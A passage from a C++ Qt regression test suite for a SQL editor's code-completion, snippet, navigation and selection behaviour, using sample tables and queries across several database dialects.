    snapshot->database = "sales";
    snapshot->schema = "dbo";
    snapshot->searchPath = {snapshot->schema};
    snapshot->verified = snapshot->tablesComplete = true;
    snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
    for (const auto &kind : {"table", "view", "materializedView"}) {
        MetadataObject object;
        object.database = "sales";
        object.schema = kind;
        object.kind = kind;
        object.name = "DailyOrders";
        snapshot->objects.push_back(object);
    }
    editor.setDiagnosticContext(snapshot->driver, snapshot->database, snapshot->schema);
    editor.setMetadataSnapshot(snapshot);
    editor.show();
    editor.setFocus();
    QSignalSpy jump(&editor, &SqlEditor::objectNavigationRequested);
    for (const auto &object : snapshot->objects) {
        const QString text = QStringLiteral("SELECT * FROM [%1].[DailyOrders]").arg(object.schema);
        editor.setPlainText(text);
        auto caret = editor.textCursor();
        caret.setPosition(int(text.indexOf("DailyOrders")) + 3);
        editor.setTextCursor(caret);
        QVERIFY(editor.triggerDefinitionJump());
        QCOMPARE(jump.size(), 1);
        const auto request = jump.takeFirst();
        QCOMPARE(request[0].toString(), object.schema);
        QCOMPARE(request[1].toString(), object.name);
        QVERIFY(request[2].toBool());
        QCOMPARE(request[3].toString(), object.kind);
        QTest::mouseClick(editor.viewport(), Qt::LeftButton, Qt::ControlModifier,
                          editor.cursorRect().center());
        QCOMPARE(jump.size(), 1);
        const auto clicked = jump.takeFirst();
        QCOMPARE(clicked[2].toBool(), object.kind != "table");
        QCOMPARE(clicked[3].toString(), object.kind);
        QCOMPARE(editor.toPlainText(), text);
    }
}

void WorkbenchRegressionTest::testManualF6Completion() {
    using namespace quesail;
    SqlEditor editor;
    ApplicationSettings settings;
    settings.editorCompletion = false;
    editor.applyPreferences(settings);
    auto snapshot = std::make_shared<MetadataSnapshot>();
    snapshot->driver = DatabaseKind::Oracle;
    snapshot->database = "app";
    snapshot->schema = "APP";
    snapshot->searchPath = {snapshot->schema};
    snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
    snapshot->verified = snapshot->columnsComplete = snapshot->tablesComplete = true;
    MetadataObject table;
    table.database = snapshot->database;
    table.schema = snapshot->schema;
    table.kind = "table";
    table.name = "SALES_ORDERS";
    table.columns = {{"ORDER_ID", "NUMBER"}};
    snapshot->objects.push_back(table);
    editor.setDiagnosticContext(snapshot->driver, snapshot->database, snapshot->schema);
    editor.setMetadataSnapshot(snapshot);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto *controller = editor.findChild<SqlCompletionController *>();
    QVERIFY(controller);
    QSignalSpy ready(controller, &SqlCompletionController::ready);
    const QVector<QPair<QString, QString>> cases{
        {"SELECT * FROM SALES_O|", "SALES_ORDERS"},
        {"SELECT s.ORDER_I| FROM SALES_ORDERS s", "ORDER_ID"}
    };
    for (const auto &entry : cases) {
        auto sql = entry.first;
        const int pos = int(sql.indexOf('|'));
        editor.setPlainText(sql.remove('|'));
        auto cursor = editor.textCursor();
        cursor.setPosition(pos);
        editor.setTextCursor(cursor);
        ready.clear();
        QTest::keyClick(&editor, Qt::Key_F6);
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = ready.last().front().value<EditorCompletionResult>();
        QVERIFY(result.explicitRequest);
        QVERIFY(std::any_of(result.items.cbegin(), result.items.cend(), [&](const auto &item) {
            return item.label == entry.second;
        }));
        QCOMPARE(editor.toPlainText(), sql);
        QTest::keyClick(&editor, Qt::Key_Escape);
    }
    ready.clear();
    QTest::keyClick(&editor, Qt::Key_F6, Qt::ControlModifier);
    QVERIFY(!ready.wait(100));
    editor.setReadOnly(true);
    QTest::keyClick(&editor, Qt::Key_F6);
    QVERIFY(!ready.wait(100));
}

void WorkbenchRegressionTest::testQuotedValueDragSelection() {
    SqlEditor editor;
    editor.resize(860, 340);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    const auto point = [&](int position) {
        QTextCursor cursor(editor.document());
        cursor.setPosition(position);
        return editor.cursorRect(cursor).center();
    };
    for (const QString value : {"示例公司", "ab😀xy", "12345", "foo''bar", "首列"}) {
        const auto text = QStringLiteral("INSERT INTO sales VALUES ('0','模拟','%1','后续')").arg(value);
        editor.setPlainText(text);
        const int first = int(text.indexOf(value));
        const auto start = point(first);
        const auto end = point(first + int(value.size()));
        QTest::mousePress(editor.viewport(), Qt::LeftButton, Qt::NoModifier, start);
        QMouseEvent move(QEvent::MouseMove, end, editor.viewport()->mapToGlobal(end),
                         Qt::NoButton, Qt::LeftButton, Qt::NoModifier);
        QApplication::sendEvent(editor.viewport(), &move);
        QTest::mouseRelease(editor.viewport(), Qt::LeftButton, Qt::NoModifier, end);
        QCOMPARE(editor.textCursor().selectionStart(), first);
        QCOMPARE(editor.textCursor().selectedText(), value);
        QCOMPARE(editor.toPlainText(), text);
    }
}

void WorkbenchRegressionTest::testPostgresCompletionNavigation() {
    using namespace quesail;
    SqlEditor editor;
    auto data = std::make_shared<MetadataSnapshot>();
    data->driver = DatabaseKind::PostgreSQL;
    data->database = "app";
    data->schema = "public";
    data->searchPath = {data->schema};
    data->refreshedMs = QDateTime::currentMSecsSinceEpoch();
    data->verified = data->tablesComplete = data->columnsComplete = true;
    MetadataObject table;
    table.database = data->database;
    table.schema = data->schema;
    table.kind = "table";
    table.name = "stock";
    table.columns = {{"id", "int"}, {"qty", "int"}, {"value", "text"}};
    data->objects.push_back(table);
    editor.setDiagnosticContext(data->driver, data->database, data->schema);
    editor.setCompletionTriggerDelayMs(0);
    editor.setMetadataSnapshot(data);
    editor.resize(840, 480);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto* popup = editor.findChild<SqlCompletionPopup*>();
    QVERIFY(popup);
    editor.setPlainText("SELECT s FROM stock s");
    auto cursor = editor.textCursor();
    cursor.setPosition(8);
    editor.setTextCursor(cursor);
    QTest::keyClicks(&editor, ".");
    QTRY_VERIFY(popup->isVisible());
    QVERIFY(popup->model()->rowCount() >= 3);
    const auto step = [&](Qt::Key key, int expectedRow) {
        QTest::keyClick(&editor, key);
        QVERIFY(popup->isVisible());
        QCOMPARE(popup->currentIndex().row(), expectedRow);
        QCOMPARE(editor.textCursor().position(), 9);
        QCOMPARE(editor.toPlainText(), QString("SELECT s. FROM stock s"));
    };
    step(Qt::Key_Down, 1);
    step(Qt::Key_Down, 2);
    step(Qt::Key_Up, 1);
    step(Qt::Key_PageDown, qMin(8, popup->model()->rowCount() - 1));
    step(Qt::Key_PageUp, qMax(0, popup->currentIndex().row() - 7));
    QTest::keyClick(&editor, Qt::Key_Escape);
    QVERIFY(!popup->isVisible());
}

void WorkbenchRegressionTest::testAutomaticAliasEnter() {
    using namespace quesail;
    SqlEditor editor;
    editor.resize(840, 480);
    editor.setCompletionTriggerDelayMs(0);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto* controller = editor.findChild<SqlCompletionController*>();
    auto* popup = editor.findChild<SqlCompletionPopup*>();
    QVERIFY(controller && popup);
    QSignalSpy ready(controller, &SqlCompletionController::ready);
    auto type = [&](QString text, const char* keys) {
        const int pos = int(text.indexOf('|'));
        editor.setPlainText(text.remove('|'));
        auto cursor = editor.textCursor();
        cursor.setPosition(pos);
        editor.setTextCursor(cursor);
        ready.clear();
        QTest::keyClicks(&editor, keys);
    };
    for (auto kind : {DatabaseKind::PostgreSQL, DatabaseKind::MySQL, DatabaseKind::Dameng}) {
        editor.setDiagnosticContext(kind, "app", "public");
        for (const auto* input : {"SELECT id | FROM stock", "SELECT id FROM stock |",
                                  "SELECT id FROM stock s, stock |",
                                  "SELECT s.id FROM stock s JOIN stock | ON s.id=a.id"}) {
            type(input, "a");
            QTRY_VERIFY(!ready.isEmpty());
            const auto result = ready.last().front().value<EditorCompletionResult>();
            QVERIFY(!result.explicitRequest && result.items.isEmpty());
            QVERIFY(!popup->isVisible());
            QTest::keyClick(&editor, Qt::Key_Return);
            QCOMPARE(editor.toPlainText(), QString(input).replace("|", "a\n"));
        }
        type("SELECT id | FROM stock", "a");
        QTRY_VERIFY(!ready.isEmpty());
        ready.clear();
        editor.showCompletion();
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(ready.last().front().value<EditorCompletionResult>().explicitRequest);
        QTRY_VERIFY(popup->isVisible());
        QTest::keyClick(&editor, Qt::Key_Escape);
        type("SELECT * FROM stock |", "wh");
        QTRY_VERIFY(popup->isVisible());
        QTest::keyClick(&editor, Qt::Key_Return);
        QCOMPARE(editor.toPlainText().trimmed(), QString("SELECT * FROM stock WHERE"));
    }
}

void WorkbenchRegressionTest::testQualifiedStarCompletion() {
    using namespace quesail;
    SqlEditor editor;
    editor.resize(840, 480);
    auto data = std::make_shared<MetadataSnapshot>();
    data->driver = DatabaseKind::Dameng;
    data->database = "app";
    data->schema = "DEMO";
    data->searchPath = {data->schema};
    data->refreshedMs = QDateTime::currentMSecsSinceEpoch();
    data->verified = data->tablesComplete = data->columnsComplete = true;
    MetadataObject table;
    table.database = data->database;
    table.schema = data->schema;
    table.kind = "table";
    table.name = "STOCK";
    table.columns = {{"ID", "INT"}, {"QTY", "INT"}};
    data->objects.push_back(table);
    editor.setDiagnosticContext(data->driver, data->database, data->schema);
    editor.setCompletionTriggerDelayMs(0);
    editor.setMetadataSnapshot(data);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto* controller = editor.findChild<SqlCompletionController*>();
    auto* popup = editor.findChild<SqlCompletionPopup*>();
    QVERIFY(controller && popup);
    QSignalSpy ready(controller, &SqlCompletionController::ready);
    const auto typeStar = [&](QString sql) {
        const int pos = int(sql.indexOf('|'));
        editor.setPlainText(sql.remove('|'));
        auto cursor = editor.textCursor();
        cursor.setPosition(pos);
        editor.setTextCursor(cursor);
        ready.clear();
        QTest::keyClicks(&editor, "*");
    };
    for (const auto* input : {"SELECT s.| FROM stock s", "SELECT TOP 5 s.| FROM stock s",
                              "SELECT UNIQUE s.| FROM stock s", "/* 示例😀 */ SELECT 1,s.|,2 FROM stock s",
                              "SELECT t.*,s.| FROM stock s JOIN stock t ON s.id=t.id"}) {
        typeStar(input);
        QTRY_VERIFY(!ready.isEmpty());
        const auto result = ready.last().front().value<EditorCompletionResult>();
        QVERIFY(!result.explicitRequest);
        QCOMPARE(result.items.size(), 1);
        const auto original = QString(input).replace('|', '*');
        QCOMPARE(editor.toPlainText(), original);
        QCOMPARE(result.items.front().begin, int(original.lastIndexOf('*')));
        QCOMPARE(result.items.front().end, int(original.lastIndexOf('*')) + 1);
        QTRY_VERIFY(popup->isVisible());
        QTest::keyClick(&editor, Qt::Key_Tab);
        QCOMPARE(editor.toPlainText(), QString(input).replace("|", "ID, s.QTY"));
        editor.undo();
        QCOMPARE(editor.toPlainText(), original);
    }
    for (const auto* input : {"SELECT s.| FROM stock s JOIN stock s ON s.id=s.id",
                              "SELECT 1 FROM stock s ORDER BY s.id, s.|",
                              "SELECT 's.|' FROM stock s"}) {
        typeStar(input);
        QTRY_VERIFY(!ready.isEmpty());
        QVERIFY(ready.last().front().value<EditorCompletionResult>().items.isEmpty());
        QVERIFY(!popup->isVisible());
    }
    for (const auto* input : {"SELECT COUNT(|) FROM stock", "SELECT s.qty | 2 FROM stock s", "SELECT | FROM stock"}) {
        typeStar(input);
        QVERIFY(!ready.wait(100));
    }
    ApplicationSettings settings;
    settings.completionPrefixOnly = true;
    settings.completionTriggerDelayMs = 0;
    editor.applyPreferences(settings);
    typeStar("SELECT s.| FROM stock s");
    QVERIFY(!ready.wait(100));
    editor.showCompletion();
    QTRY_VERIFY(!ready.isEmpty());
    QVERIFY(ready.last().front().value<EditorCompletionResult>().explicitRequest);
}

void WorkbenchRegressionTest::testCompletionPrefixTriggers() {
    SqlEditor editor;
    editor.setDiagnosticContext(quesail::DatabaseKind::MySQL, "test", "test");
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto *controller = editor.findChild<SqlCompletionController *>();
    QVERIFY(controller);
    QSignalSpy ready(controller, &SqlCompletionController::ready);
    ApplicationSettings settings;
    settings.completionMinPrefix = 3;
    settings.completionTriggerDelayMs = 0;
    editor.applyPreferences(settings);
    const auto type = [&](QString text, const char *keys) {
        const int pos = int(text.indexOf('|'));
        editor.setPlainText(text.remove('|'));
        auto cursor = editor.textCursor();
        cursor.setPosition(pos);
        editor.setTextCursor(cursor);
        ready.clear();
        QTest::keyClicks(&editor, keys);
    };
    type("|ECT * FROM users", "se");
    QVERIFY(!ready.wait(120));
    QTest::keyClicks(&editor, "l");
    QTRY_VERIFY(!ready.isEmpty());
    QCOMPARE(editor.toPlainText(), QString("selECT * FROM users"));
    QTest::keyClick(&editor, Qt::Key_Backspace);
    ready.clear();
    QVERIFY(!ready.wait(120));
    type("SELECT|", " ");
    QTRY_VERIFY(!ready.isEmpty());

    settings.completionPrefixOnly = true;
    settings.completionMinPrefix = 1;
    editor.applyPreferences(settings);
    for (const auto *keys : {" ", ".", ",", "(", ":", "=>", "{", "%", "@", "$", "#"}) {
        type("SELECT|", keys);
        QVERIFY2(!ready.wait(100), keys);
    }
    type("SELECT u.| FROM users u", "n");
    QTRY_VERIFY(!ready.isEmpty());
    type("SELECT|", " ");
    editor.showCompletion();
    QTRY_VERIFY(!ready.isEmpty());
    QVERIFY(ready.last().front().value<EditorCompletionResult>().explicitRequest);
}

void WorkbenchRegressionTest::testCompletionBeforeClause() {
    using namespace quesail;
    SqlEditor editor;
    editor.resize(760, 430);
    editor.setDiagnosticContext(DatabaseKind::SQLServer, "app", "dbo");
    editor.setCompletionTriggerDelayMs(0);
    auto snapshot = std::make_shared<MetadataSnapshot>();
    snapshot->driver = DatabaseKind::SQLServer;
    snapshot->database = "app";
    snapshot->schema = "dbo";
    snapshot->searchPath = {snapshot->schema};
    snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
    snapshot->verified = snapshot->columnsComplete = snapshot->tablesComplete = true;
    MetadataObject table;
    table.database = snapshot->database;
    table.schema = snapshot->schema;
    table.kind = "table";
    table.name = "users";
    table.columns = {{"id", "int"}, {"name", "text"}};
    snapshot->objects.push_back(table);
    editor.setMetadataSnapshot(snapshot);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto *popup = editor.findChild<SqlCompletionPopup *>();
    QVERIFY(popup);
    const QString prefix = QStringLiteral("/* 用户😀 */ ");
    const auto field = [&] {
        const auto *model = popup->model();
        for (int row = 0; row < model->rowCount(); ++row) {
            const auto index = model->index(row, 0);
            if (index.data().toString() == "name") return index;
        }
        return QModelIndex{};
    };
    const QVector<QPair<QString, QString>> boundaries{
        {"SELECT", "FROM users; SELECT 2;"},
        {"UPDATE users SET", "WHERE id=1; SELECT 2;"},
        {"SELECT * FROM users WHERE", "IS NOT NULL; SELECT 2;"}
    };
    for (const auto &boundary : boundaries) {
        const auto &head = boundary.first;
        const auto &tail = boundary.second;
        for (const auto &typed : {QString{}, QStringLiteral("na")}) {
            editor.setPlainText(prefix + head + tail);
            auto cursor = editor.textCursor();
            cursor.setPosition(int(prefix.size() + head.size()));
            editor.setTextCursor(cursor);
            QTest::keyClick(&editor, Qt::Key_Space);
            QTest::keyClicks(&editor, typed);
            const QString before = prefix + head + " " + typed + tail;
            QCOMPARE(editor.toPlainText(), before);
            QTRY_VERIFY(popup->isVisible() && field().isValid());
            popup->setCurrentIndex(field());
            QTest::keyClick(&editor, Qt::Key_Tab);
            QCOMPARE(editor.toPlainText(), prefix + head + " name " + tail);
            QCOMPARE(editor.textCursor().position(), int(prefix.size() + head.size() + 5));
            editor.undo();
            QCOMPARE(editor.toPlainText(), before);
        }
    }
    editor.setPlainText(prefix + "SELECT COUNT FROM users");
    auto cursor = editor.textCursor();
    cursor.setPosition(int(prefix.size()) + 12);
    editor.setTextCursor(cursor);
    QTest::keyClicks(&editor, "(");
    QTRY_VERIFY(popup->isVisible() && field().isValid());
    popup->setCurrentIndex(field());
    QTest::keyClick(&editor, Qt::Key_Tab);
    QCOMPARE(editor.toPlainText(), prefix + "SELECT COUNT(name FROM users");
}

void WorkbenchRegressionTest::testCompletionBomOffsets() {
    SqlEditor editor;
    editor.resize(720, 420);
    editor.setDiagnosticContext(quesail::DatabaseKind::MySQL);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto *controller = editor.findChild<SqlCompletionController *>();
    auto *popup = editor.findChild<SqlCompletionPopup *>();
    QVERIFY(controller && popup);
    const QString bom(QChar(0xfeff));
    const QString tail = QStringLiteral(" 1; SELECT 2;");
    for (const auto &prefix : {bom, bom + QStringLiteral("/* 备注😀 */ ")}) {
        const auto input = prefix + "sel" + tail;
        editor.setPlainText(input);
        auto caret = editor.textCursor();
        caret.setPosition(int(prefix.size()) + 3);
        editor.setTextCursor(caret);
        controller->request(SqlCompletionController::Activation::Manual);
        QTRY_VERIFY(popup->isVisible());
        QModelIndex select;
        for (int row = 0; row < popup->model()->rowCount(); ++row) {
            const auto index = popup->model()->index(row, 0);
            if (index.data().toString() == "SELECT") select = index;
        }
        QVERIFY(select.isValid());
        popup->setCurrentIndex(select);
        QTest::keyClick(&editor, Qt::Key_Tab);
        QCOMPARE(editor.toPlainText(), prefix + "SELECT" + tail);
        QCOMPARE(editor.textCursor().position(), int(prefix.size()) + 6);
        editor.undo();
        QCOMPARE(editor.toPlainText(), input);
    }
}

void WorkbenchRegressionTest::testCompletionKeywordCase() {
    using quesail::sql::compiler::KeywordCase;
    SqlEditor editor;
    editor.setDiagnosticContext(quesail::DatabaseKind::MySQL, "test", "test");
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto *popup = editor.findChild<SqlCompletionPopup *>();
    QVERIFY(popup);
    ApplicationSettings settings;
    settings.completionTriggerDelayMs = 0;
    const auto accept = [&](KeywordCase style, const char *typed, Qt::Key key, const QString &expected) {
        settings.formatting.keywordCase = style;
        editor.applyPreferences(settings);
        editor.clear();
        QTest::keyClicks(&editor, typed);
        QTRY_VERIFY(popup->isVisible() && popup->currentIndex().row() == 0);
        QTest::keyClick(&editor, key);
        QCOMPARE(editor.toPlainText(), expected);
        QCOMPARE(editor.textCursor().position(), int(expected.size()));
        QVERIFY(!popup->isVisible());
    };
    accept(KeywordCase::Upper, "sel", Qt::Key_Tab, "SELECT");
    accept(KeywordCase::Lower, "SEL", Qt::Key_Return, "select");
    accept(KeywordCase::Lower, "SELECT * FRo", Qt::Key_Tab, "SELECT * from");
    accept(KeywordCase::Preserve, "Sel", Qt::Key_Enter, "Select");
    accept(KeywordCase::Preserve, "sel", Qt::Key_Return, "select");
    accept(KeywordCase::Preserve, "SEL", Qt::Key_Tab, "SELECT");
    editor.setDiagnosticContext(quesail::DatabaseKind::Oracle, "app", "APP");
    accept(KeywordCase::Lower, "drop sequence i", Qt::Key_Tab, "drop sequence if exists");
}

void WorkbenchRegressionTest::testCompletionOverlayLifetime() {
    QWidget host;
    host.resize(850, 560);
    host.show();
    host.activateWindow();
    for (bool overlay : {false, true}) {
        SqlEditor editor(&host, overlay ? &host : nullptr);
        editor.resize(720, 400);
        editor.setDiagnosticContext(quesail::DatabaseKind::Oracle);
        editor.show();
        editor.setFocus();
        QTRY_VERIFY(editor.hasFocus());
        auto *controller = editor.findChild<SqlCompletionController *>();
        auto *popup = host.findChild<SqlCompletionPopup *>();
        QVERIFY(controller && popup);
        editor.setPlainText("sel; SELECT 2");
        auto cursor = editor.textCursor();
        cursor.setPosition(3);
        editor.setTextCursor(cursor);
        EditorCompletionResult result;
        result.items.push_back({"SELECT", "SELECT", "query", "keyword", 0, 3, 6, 0, {}});
        controller->ready(result);
        QVERIFY(popup->isVisible());
        editor.resize(720, 6);
        QTRY_VERIFY(!popup->isVisible());
        controller->ready(result);
        QVERIFY(!popup->isVisible());
        editor.resize(720, 400);
        controller->ready(result);
        QVERIFY(popup->isVisible());
        editor.setReadOnly(true);
        QVERIFY(!popup->isVisible());
        editor.setReadOnly(false);
        controller->ready(result);
        QVERIFY(popup->isVisible());
        cursor.setPosition(0);
        cursor.setPosition(3, QTextCursor::KeepAnchor);
        editor.setTextCursor(cursor);
        QVERIFY(!popup->isVisible());
        controller->ready(result);
        QVERIFY(!popup->isVisible());
        QTest::keyClick(&editor, Qt::Key_Tab);
        QCOMPARE(editor.toPlainText().trimmed(), QString("sel; SELECT 2"));
        editor.undo();
        QCOMPARE(editor.toPlainText(), QString("sel; SELECT 2"));
        editor.moveCursor(QTextCursor::Start);
        cursor = editor.textCursor();
        cursor.setPosition(3);
        editor.setTextCursor(cursor);
        controller->ready(result);
        QVERIFY(popup->isVisible());
        editor.hide();
        QVERIFY(popup->isHidden());
        editor.show();
        QVERIFY(!popup->isVisible());
    }
}

void WorkbenchRegressionTest::testCompletionPopupKeys() {
    SqlEditor editor;
    editor.resize(680, 430);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto *controller = editor.findChild<SqlCompletionController *>();
    auto *popup = editor.findChild<SqlCompletionPopup *>();
    QVERIFY(controller && popup);
    const QString prefix = QString::fromUtf8("/* 查询😀 */ ");
    const int start = int(prefix.size());
    const auto present = [&](int extra = 0) {
        editor.setPlainText(prefix + "sel");
        editor.moveCursor(QTextCursor::End);
        EditorCompletionResult result;
        result.items.push_back({"SELECT", "SELECT", "query", "keyword", start, start + 3 + extra, 6, 0, {}});
        controller->ready(result);
        return popup->isVisible();
    };
    for (const auto key : {Qt::Key_Tab, Qt::Key_Return, Qt::Key_Enter}) {
        QVERIFY(present());
        QTest::keyClick(&editor, key);
        QCOMPARE(editor.toPlainText(), prefix + "SELECT");
        QCOMPARE(editor.textCursor().position(), start + 6);
        QVERIFY(!popup->isVisible());
    }
    QVERIFY(present());
    QTest::keyClick(&editor, Qt::Key_Space);
    QCOMPARE(editor.toPlainText(), prefix + "sel ");
    QVERIFY(present());
    QTest::keyClick(&editor, Qt::Key_Escape);
    QVERIFY(!popup->isVisible());
    QCOMPARE(editor.toPlainText(), prefix + "sel");

    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    const auto path = dir.filePath("settings.json");
    QFile config(path);
    QVERIFY(config.open(QIODevice::WriteOnly));
    config.write(R"({"version":1,"completionAcceptOnEnter":false})");
    config.close();
    const auto settings = loadApplicationSettings(path);
    QVERIFY(!settings.completionAcceptOnEnter);
    const auto store = dir.filePath("preferences.sqlite");
    saveApplicationSettings(store, settings);
    editor.applyPreferences(loadApplicationSettings(store));
    for (const auto key : {Qt::Key_Return, Qt::Key_Enter}) {
        QVERIFY(present());
        QTest::keyClick(&editor, key);
        QCOMPARE(editor.toPlainText(), prefix + "sel\n");
        QVERIFY(!popup->isVisible());
    }
    QVERIFY(present());
    QTest::keyClick(&editor, Qt::Key_Tab);
    QCOMPARE(editor.toPlainText(), prefix + "SELECT");

    editor.applyPreferences(ApplicationSettings{});
    QVERIFY(present());
    QTest::keyClick(&editor, Qt::Key_Return);
    QCOMPARE(editor.toPlainText(), prefix + "SELECT");

    // A model refresh may temporarily leave no current row. Neither that
    // nor an unusable replacement should consume an ordinary editing key.
    QVERIFY(present());
    popup->setCurrentIndex({});
    QTest::keyClick(&editor, Qt::Key_Tab);
    QCOMPARE(editor.toPlainText(), prefix + "sel    ");
    QVERIFY(present(1));
    QTest::keyClick(&editor, Qt::Key_Return);
    QCOMPARE(editor.toPlainText(), prefix + "sel\n");
    QVERIFY(!popup->isVisible());
    QVERIFY(present());
    popup->setCurrentIndex(popup->model()->index(0, 1));
    QTest::keyClick(&editor, Qt::Key_Tab);
    QCOMPARE(editor.toPlainText(), prefix + "SELECT");
}

void WorkbenchRegressionTest::testSnippetCompletionTabStops() {
    using namespace quesail;
    auto data = std::make_shared<MetadataSnapshot>();
    data->driver = DatabaseKind::MySQL;
    data->database = data->schema = "app";
    data->searchPath = {data->schema};
    data->refreshedMs = QDateTime::currentMSecsSinceEpoch();
    data->verified = data->columnsComplete = data->tablesComplete = true;
    MetadataObject table;
    table.kind = "table";
    table.name = "parcel_archive";
    table.database = table.schema = data->database;
    table.columns = {{"weight", "int"}};
    data->objects.push_back(table);
    SqlEditor editor;
    editor.setDiagnosticContext(data->driver, data->database, data->schema);
    editor.setCompletionTriggerDelayMs(0);
    editor.setMetadataSnapshot(data);
    editor.resize(840, 480);
    editor.show();
    editor.activateWindow();
    editor.setFocus();
    QTRY_VERIFY(editor.hasFocus());
    auto *popup = editor.findChild<SqlCompletionPopup *>();
    QVERIFY(popup);
    for (const auto key : {Qt::Key_Tab, Qt::Key_Return}) {
        editor.setPlainText("SELECT 1;\n");
        editor.moveCursor(QTextCursor::End);
        QVERIFY(editor.insertSnippetWithPlaceholders(
            "/* 货物 😀 */\r\nSELECT * FROM ${1:table} p\r\nWHERE p.${2:field} = ${3};$0"));
        QCOMPARE(editor.textCursor().selectedText(), QString("table"));
        QTest::keyClicks(&editor, "parcel_ar");
        QTRY_VERIFY(popup->isVisible());
        QTRY_COMPARE(popup->currentIndex().data().toString(), QString("parcel_archive"));
        QTest::keyClick(&editor, key);
        QCOMPARE(editor.toPlainText(), QString("SELECT 1;\n/* 货物 😀 */\nSELECT * FROM parcel_archive p\nWHERE p.field = ;"));
        QTest::keyClick(&editor, Qt::Key_Tab);
        QCOMPARE(editor.textCursor().selectedText(), QString("field"));
        QTest::keyClick(&editor, Qt::Key_Tab);
        QCOMPARE(editor.textCursor().position(), int(editor.toPlainText().lastIndexOf(';')));
        QTest::keyClick(&editor, Qt::Key_Tab);
        QCOMPARE(editor.textCursor().position(), int(editor.toPlainText().size()));
        QVERIFY(!editor.advanceSnippetTabStop());
    }
    const QString raw = "SELECT ${1:col} FROM ${2:src}";
    editor.setPlainText("SELECT 1;\n");
    editor.moveCursor(QTextCursor::End);
    QVERIFY(editor.insertSnippetWithPlaceholders(raw));
    editor.undo();
    QVERIFY(!editor.advanceSnippetTabStop());
    QVERIFY(editor.insertSnippetWithPlaceholders(raw));
    editor.setPlainText("SELECT 42;");
    QVERIFY(!editor.advanceSnippetTabStop());
    editor.setPlainText({});
    QVERIFY(editor.insertSnippetWithPlaceholders("${1:src}$0"));
    editor.insertPlainText("parcel_archive");
    QVERIFY(editor.advanceSnippetTabStop());
    QCOMPARE(editor.textCursor().position(), int(editor.toPlainText().size()));
}

void WorkbenchRegressionTest::testScopedCompletionComments() {
    using namespace quesail;
    for (auto kind : {DatabaseKind::Iris, DatabaseKind::Cache, DatabaseKind::PostgreSQL}) {
        auto snapshot = std::make_shared<MetadataSnapshot>();
        snapshot->driver = kind;
        snapshot->database = "shop";
        snapshot->schema = "public";
        snapshot->caseSensitive = kind == DatabaseKind::PostgreSQL;
        snapshot->searchPath = {snapshot->schema};
        snapshot->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        snapshot->verified = snapshot->columnsComplete = snapshot->tablesComplete = true;
        MetadataObject table;
        table.database = snapshot->database;
        table.schema = snapshot->schema;
        table.kind = "table";
        table.name = "orders";
        table.columns = {{"order_code", "varchar(64)"}};
        table.columns.first().comments = "订单编码";
        snapshot->objects.push_back(table);
        table.name = "shipments";
        table.columns.first().name = "tracking";
        table.columns.first().comments = "物流单号";
        snapshot->objects.push_back(table);

        SqlEditor editor;
        editor.setDiagnosticContext(kind, snapshot->database, snapshot->schema);
        editor.setMetadataSnapshot(snapshot);
        editor.resize(840, 480);
        editor.show();
        editor.activateWindow();
        editor.setFocus();
        QTRY_VERIFY(editor.hasFocus());
        auto *popup = editor.findChild<SqlCompletionPopup *>();
        QVERIFY(popup);
        QStringList queries{
            "SELECT * FROM orders o WHERE o.|",
            "SELECT o.| FROM orders o JOIN shipments s ON ",
            "SELECT * FROM shipments o WHERE EXISTS (SELECT o.| FROM orders o WHERE ",
            "SELECT * FROM shipments o; SELECT o.| FROM orders o",
            "SELECT o.| FROM orders o UNION ALL SELECT tracking FROM shipments o"};
        if (isInterSystems(kind))
            queries << "SELECT %NOLOCK * FROM orders o WHERE o.order_code [ 'x' AND o.|";
        for (auto sql : queries) {
            const int point = int(sql.indexOf('|'));
            editor.setPlainText(sql.remove(point, 1));
            auto cursor = editor.textCursor();
            cursor.setPosition(point);
            editor.setTextCursor(cursor);
            editor.showCompletion();
            QTRY_VERIFY(popup->isVisible());
            bool found = false;
            for (int row = 0; row < popup->model()->rowCount(); ++row) {
                const auto index = popup->model()->index(row, 0);
                const auto name = index.data().toString();
                QVERIFY2(name != "tracking", qPrintable(sql));
                if (name != "order_code") continue;
                found = true;
                QCOMPARE(index.data(CompletionCommentRole).toString(), QString("订单编码"));
                QVERIFY(index.data(Qt::ToolTipRole).toString().contains("订单编码"));
                QVERIFY(index.sibling(row, 1).data().toString().contains("订单编码"));
            }
            QVERIFY2(found, qPrintable(sql));
            QTest::keyClick(&editor, Qt::Key_Escape);
        }
    }
}

void WorkbenchRegressionTest::testSnippetReplacementBoundaries() {
    QString sql;
    int caret = 0;
    SqlCompletionController controller([&] { return std::make_pair(sql, caret); });
    controller.setContext(quesail::DatabaseKind::MySQL, "app", "app", false);
    controller.setSnippets({{"active_filter", "filter"}, {"active filter", "multiword"}});
    QSignalSpy ready(&controller, &SqlCompletionController::ready);
    const QString from = QStringLiteral("/* 条件😀 */ SELECT * FROM items ");
    const QString inserted = from + "{{snippet: active_filter}}";
    const QVector<QPair<QString, QString>> cases{
        {"ac| WHERE k=1; SELECT 2", " WHERE k=1; SELECT 2"},
        {"ac|; SELECT 2", "; SELECT 2"},
        {"ac|} LIMIT 1", " LIMIT 1"},
        {"ac|tive filter}} LIMIT 1", " LIMIT 1"},
